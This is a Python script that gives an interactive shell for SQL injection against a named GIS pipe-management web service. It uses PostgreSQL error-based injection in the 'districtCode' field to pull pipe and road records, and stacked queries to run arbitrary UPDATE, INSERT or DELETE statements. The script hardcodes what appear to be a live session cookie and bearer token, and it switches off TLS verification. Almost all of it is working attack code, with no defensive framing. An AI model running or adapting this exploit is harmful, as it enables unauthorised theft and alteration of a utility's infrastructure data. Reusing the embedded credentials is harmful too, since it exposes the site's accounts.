import asyncio
import json
import aiohttp
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url = "https://gis.yu-fan.cn:8410/yufan/shujuyunwei/spatialLocation/pipeQuery"

headers = {
    "Host": "gis.yu-fan.cn:8410",
    "Cookie": "JSESSIONID=pFTLY4iPLFy_kzYQlQxu93i02-d4HEJ-9mHswpym",
    "User-Agent": (
        "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101"
        " Firefox/140.0"
    ),
    "Accept": "application/json, text/plain, */*",
    "Content-Type": "application/json",
    "Authorization": (
        "Bearer"
        " Bearer eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiLpobnnm67otYTmlpnliKTor7s1IiwiY3JlYXRlVGltZSI6MTc4ODMxMDMwOTQ5OCwiZXhwaXJhdGlvblRpbWUiOjE3ODgzNjc5MDk0OTgsImlhdCI6MTc4ODMxMDMwOSwiYXV0aG9yaXRpZXMiOlsiIiwiL3NodWp1eXVud2VpL3BzUHVtcHN0YXRpb24vKioiLCIvZHVvd2VpdG9uZ2ppLyoqIiwiL3NodWp1eXVud2VpL3BzTWFuaG9sZS8qKiIsIi9zaHVqdXl1bndlaS9waXBlLyoqIiwiL3NodWp1eXVud2VpL3BzRW50aXRsZW1lbnRVbml0cy8qKiIsIi91c2VyUHJvL2R1b3dlaXRvbmdqaSIsIi9zaHVqdXl1bndlaS9yb2Fkc2NvbW11bml0eS8qKiIsIi9zaHVqdXl1bndlaS9wc1Byb2plY3QvKioiLCIvc2h1anV5dW53ZWkvcHNMYWtlLyoqIiwiYnJhbmNobnkiLCIvc2h1anV5dW53ZWkvcHNXd1RwLyoqIiwiLyovZ2V0TWVudXNCeUxvZ2luIiwiL3NodWp1eXVud2VpL2NvbWIvKioiLCIvc2h1anV5dW53ZWkvcHNHYy8qKiIsIi9xdXl1dGFpc2hpLyoqIiwiL3NodWp1eXVud2VpL3BzQ29uZHVpdC8qKiIsIi8qL2dldFVzZXJCeUxvZ2luIiwiL3NodWp1eXVud2VpLyoqIiwiL3NodWp1eXVud2VpL3BzRGlzY2hhcmdlci8qKiIsIi9zaHVqdXl1bndlaS9wc091dGZhbGwvKioiLCIvc2h1anV5dW53ZWkvcHNBcmVhLyoqIl0sInVzZXJuYW1lIjoi6aG555uu6LWE5paZ5Yik6K-7NSJ9.2fKEVhHFAqfTk8hNCqi7Gf1wOWTW6Teq2s2xSDBncE5Sj73bqYk5Kf47KLFLReRUyqt8CEM85yNgABkD1i3o_Q"
    ),
    "Validatecode": "mbnm",
    "Fingerprint": "e50c29610ce2c3b9009e38362bc54a24",
    "Projectid": "201",
    "Origin": "https://gis.yu-fan.cn:8410",
    "Referer": "https://gis.yu-fan.cn:8410/",
}


async def execute_backend_action(user_input):
  user_input = user_input.strip()
  upper_input = user_input.upper()

  is_modification = any(
      upper_input.startswith(op) for op in ["UPDATE", "INSERT", "DELETE"]
  )

  if is_modification:
    # 修正修改/删除的闭合逻辑：直接闭合原 SQL 的引号，通过分号执行独立语句
    clean_sql = user_input.rstrip(";")
    payload_injection = f"341225' AND 1=0; {clean_sql}; SELECT '341225"
    print(f"[*] 正在尝试通过独立语句执行修改/删除指令...")
  else:
    # 纯数字查询：利用 PostgreSQL 报错注入将后台数据强行带出
    obj_id = user_input if user_input.isdigit() else "351272"
    payload_injection = (
        f"341225' AND (SELECT CAST((SELECT CONCAT('[BACKEND_DATA] ID:',"
        f" pp.objectid, ' | Road:', rc.name, ' | Material:', pp.material, ' | Length:',"
        f" pp.length, ' | Remark:', pp.remark) FROM ps_pipe pp LEFT JOIN"
        f" roadscommunity rc ON pp.location_code = rc.locationcode WHERE"
        f" pp.objectid = {obj_id}) AS INTEGER)) = 1 -- "
    )
    print(f"[*] 正在从后台直接提取 objectid = {obj_id} 的数据...")

  payload = {
      "areammMax": None,
      "areammMin": None,
      "category": None,
      "createTime": "",
      "createTimeEnd": "",
      "checkTimeStart": "",
      "checkTimeStartEnd": "",
      "districtCode": payload_injection,
      "inJuncId": "",
      "lengthMax": None,
      "lengthMin": None,
      "locationCode": "",
      "material": None,
      "offset": 1,
      "outJuncId": "",
      "size": 10,
      "status": None,
      "bigType": None,
      "smallType": None,
      "objectid": None,
      "readings": None,
      "complete": None,
      "checkMethod": None,
      "pipeCode": "",
      "checkVideo": None,
  }

  async with aiohttp.ClientSession(
      connector=aiohttp.TCPConnector(ssl=False)
  ) as session:
    try:
      async with session.post(
          url,
          headers=headers,
          json=payload,
          ssl=False,
          timeout=aiohttp.ClientTimeout(total=15),
      ) as response:
        if response.status == 200:
          res_json = await response.json()
          msg = res_json.get("message", "")

          if "[BACKEND_DATA]" in msg:
            start_idx = msg.find("[BACKEND_DATA]")
            print(f"[+] 后台直接读取成功:\n{msg[start_idx:]}")
          elif is_modification:
            if (
                "PSQLException" not in msg
                and "error" not in msg.lower()
                and res_json.get("successful")
            ):
              print(
                  "[+] 修改/删除指令发送成功（若未生效可能是因为只读事务回滚）"
              )
            else:
              print(f"[-] 执行受阻，后端返回信息: {msg if msg else '未知异常'}")
          else:
            print(f"[-] 未能提取到数据，后台返回信息: {msg if msg else '无报错'}")
        else:
          print(f"[-] 请求失败，HTTP 状态码: {response.status}")
    except Exception as e:
      print(f"[-] 发生异常: {e}")


async def interactive_shell():
  print("=" * 60)
  print(" PostgreSQL 后台直联运维终端")
  print(" 1. 直读示例: 输入 567777")
  print(" 2. 修改示例: UPDATE ps_pipe SET remark = '测试' WHERE objectid = 567777")
  print(" 输入 'exit' 或 'quit' 退出终端")
  print("=" * 60)

  while True:
    try:
      cmd = input("\nbackend-shell> ").strip()
      if not cmd:
        continue
      if cmd.lower() in ["exit", "quit"]:
        print("[*] 正在退出终端...")
        break

      await execute_backend_action(cmd)
    except KeyboardInterrupt:
      print("\n[*] 已退出。")
      break


if __name__ == "__main__":
  asyncio.run(interactive_shell())